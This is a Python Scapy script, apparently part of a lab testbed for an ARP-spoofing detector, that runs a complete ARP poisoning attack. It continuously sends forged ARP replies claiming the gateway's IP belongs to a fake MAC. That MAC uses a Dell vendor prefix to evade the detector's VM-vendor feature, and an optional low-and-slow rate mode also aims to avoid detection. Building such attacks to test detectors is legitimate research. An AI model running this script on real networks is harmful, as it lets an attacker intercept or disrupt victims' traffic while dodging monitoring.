#!/usr/bin/env python3
"""
S4 — Scapy ARP spoofing with non-VM OUI (fake MAC: Dell 00:14:22)
Run on VM-Attacker (Kali Linux): sudo python3 vm_attacker_s4_scapy.py

Tests two things simultaneously:
  (1) Tool diversity — Scapy vs arpspoof/bettercap used in training
  (2) OUI evasion  — attacker spoofs a physical workstation OUI (Dell 00:14:22)
                     so F6=0 for S4 attack windows (unlike all other scenarios)

F6 design note: In S1–S3, S5–S10 all VMs share OUI 00:0C:29 → F6=1.
In S4, fake OUI → F6=0 for attacker. E2 ablation confirms behavioral
features (F1–F5, F7–F10) detect S4 without relying on F6.

Usage:
    sudo python3 vm_attacker_s4_scapy.py [duration_seconds]
    (default: 600s)
"""

import sys
import time
import signal
from scapy.all import ARP, Ether, sendp, conf

IFACE = "eth0"
VICTIM_IP = "192.168.3.100"
GATEWAY_IP = "192.168.3.1"
_dur_args = [a for a in sys.argv[1:] if a != "--slow"]
DURATION = int(_dur_args[0]) if _dur_args else 600

# Fake MAC: Dell OUI 00:14:22 — mimics a physical workstation (non-VM)
# F6=0 for all packets sent by this script → OUI evasion test
FAKE_MAC = "00:14:22:01:23:45"

conf.verb = 0
running = True


def signal_handler(sig, frame):
    global running
    print("\nStopping S4...")
    running = False


signal.signal(signal.SIGINT, signal_handler)
signal.signal(signal.SIGTERM, signal_handler)


def forge_arp_reply(target_ip, target_mac_is_broadcast=True):
    """Craft unsolicited ARP reply claiming GATEWAY_IP is at FAKE_MAC."""
    pkt = (
        Ether(src=FAKE_MAC, dst="ff:ff:ff:ff:ff:ff")
        / ARP(
            op=2,           # reply
            hwsrc=FAKE_MAC,
            psrc=GATEWAY_IP,
            pdst=VICTIM_IP,
        )
    )
    return pkt


print(f"S4 — Scapy ARP spoofing (fake OUI: {FAKE_MAC})")
print(f"  Claiming {GATEWAY_IP} is at {FAKE_MAC}")
print(f"  Target : {VICTIM_IP}")
print(f"  Duration: {DURATION}s")
print(f"  Press Ctrl+C to stop early.")
print()

pkt = forge_arp_reply(VICTIM_IP)
# Rate modes: normal (~40 pkt/min) or slow (~8 pkt/min for adversarial test)
SLOW_RATE = "--slow" in sys.argv
INTERVAL = 7.5 if SLOW_RATE else 1.5  # slow: ~8 pkt/min, normal: ~40 pkt/min

if SLOW_RATE:
    print(f"  Mode: SLOW-RATE (~8 pkt/min) — adversarial low-and-slow test")

start = time.time()
count = 0

while running and (time.time() - start) < DURATION:
    sendp(pkt, iface=IFACE, verbose=False)
    count += 1
    if count % 10 == 0:
        elapsed = time.time() - start
        print(f"  {elapsed:.0f}s — {count} packets sent", flush=True)
    time.sleep(INTERVAL)

print(f"\nS4 done. Total packets sent: {count}")
